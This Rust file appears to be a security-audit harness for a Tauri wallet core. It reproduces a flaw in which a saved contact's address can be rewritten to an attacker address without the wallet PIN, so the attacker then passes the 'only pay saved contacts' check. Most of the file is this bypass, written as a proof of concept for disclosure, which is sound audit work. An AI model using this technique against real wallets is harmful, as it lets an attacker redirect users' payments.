//! Harness for contact-edit-no-pin, Rust wallet core (main and other commits after e80ba165).
//!
//! Compiled as module `paws_harness::contact_edit_no_pin` of paws-wallet-core, the crate that
//! ../../_rust-wallet-core/make-core.mjs builds from the checkout's own Rust files. It calls the app's own
//! #[tauri::command] functions, `commands::contacts::{add_contact, update_contact, list_contacts}`, the ones the
//! Address book screen invokes. `tauri::State` comes from the audit stub (stubs/tauri); the command bodies are the
//! checkout's. The wallet has a PIN (1234), and the harness never passes it: the commands have no PIN parameter.
//! Then, with "only pay saved contacts" on, `commands::wallet::check_recipient` (what send.prepare runs) is asked
//! about the new address.
//!
//! Usage: paws-repro contact-edit-no-pin <empty temp dir> <attacker address>
//! Output: one JSON object per line.
use serde_json::{Value, json};
use tauri::State;
use zeroize::Zeroizing;

use crate::commands::contacts::{add_contact, list_contacts, update_contact};
use crate::commands::wallet::{check_recipient, manage};
use crate::storage::{Storage, safety_preferences};

const BOB: &str = "0x70997970C51812dc3A010C7d01b50e0d17dc79C8";
const CHAIN: &str = "eip155:11155111";

fn emit(v: Value) {
    println!("{v}");
}

pub fn main() {
    let args: Vec<String> = std::env::args().skip(2).collect();
    let (Some(root), Some(attacker)) = (args.first(), args.get(1)) else {
        eprintln!("usage: paws-repro contact-edit-no-pin <empty temp dir> <attacker address>");
        std::process::exit(2);
    };
    let root = std::path::PathBuf::from(root);
    let attacker = attacker.clone();
    tauri::async_runtime::block_on(async move {
        let fail = |step: &str, e: String| -> ! {
            emit(json!({ "step": step, "ok": false, "error": e }));
            std::process::exit(2)
        };
        let storage = Storage::new(root.join("profiles"));
        if let Err(e) = storage.create_profile("audit".into(), Zeroizing::new("audit-only device password".into())).await {
            fail("profile", e.to_string());
        }
        if let Err(e) = manage(&storage, "wallet.create".into(), json!({ "name": "main", "passphrase": "1234" })).await {
            fail("wallet.create", e.to_string());
        }
        let _ = manage(&storage, "wallet.lock".into(), json!({ "name": "main" })).await;
        emit(json!({ "step": "wallet main created with PIN 1234, then locked", "ok": true }));
        let (v, canon) = safety_preferences::value("only_contacts", "true").unwrap_or_else(|e| fail("value", e.to_string()));
        if let Err(e) = storage.safety_prefs_set("only_contacts", v, &canon, "settings").await {
            fail("safety_prefs_set", format!("{e:?}"));
        }
        emit(json!({ "step": "only_contacts on", "ok": true }));
        let bob = match add_contact(State::from(&storage), "Bob".into(), BOB.into(), CHAIN.into()).await {
            Ok(c) => c,
            Err(e) => fail("add_contact", e.to_string()),
        };
        emit(json!({ "step": "add_contact(Bob) [no PIN parameter]", "ok": true, "contact": bob }));
        let before = check_recipient(&storage, "main", &attacker).await;
        emit(json!({ "step": "check_recipient(attacker) before edit", "result": before.as_ref().map(|_| "allowed".to_owned()).unwrap_or_else(|e| format!("refused: {e}")) }));
        // The attack: rewrite Bob's address. No PIN is asked for or passed; none can be.
        let edited = update_contact(State::from(&storage), bob.id.clone(), "Bob".into(), attacker.clone(), CHAIN.into()).await;
        emit(json!({
            "step": "update_contact(Bob -> attacker) [no PIN parameter]",
            "ok": edited.is_ok(),
            "result": edited.as_ref().map(|c| json!(c)).unwrap_or_else(|e| json!(e.to_string())),
        }));
        match list_contacts(State::from(&storage)).await {
            Ok(list) => emit(json!({ "step": "list_contacts after", "contacts": list })),
            Err(e) => fail("list_contacts", e.to_string()),
        }
        let after = check_recipient(&storage, "main", &attacker).await;
        emit(json!({ "step": "check_recipient(attacker) after edit", "result": after.as_ref().map(|_| "allowed".to_owned()).unwrap_or_else(|e| format!("refused: {e}")) }));
        emit(json!({ "summary": { "edited_without_pin": edited.is_ok(), "attacker_refused_before": before.is_err(), "attacker_allowed_after": after.is_ok() } }));
    });
}
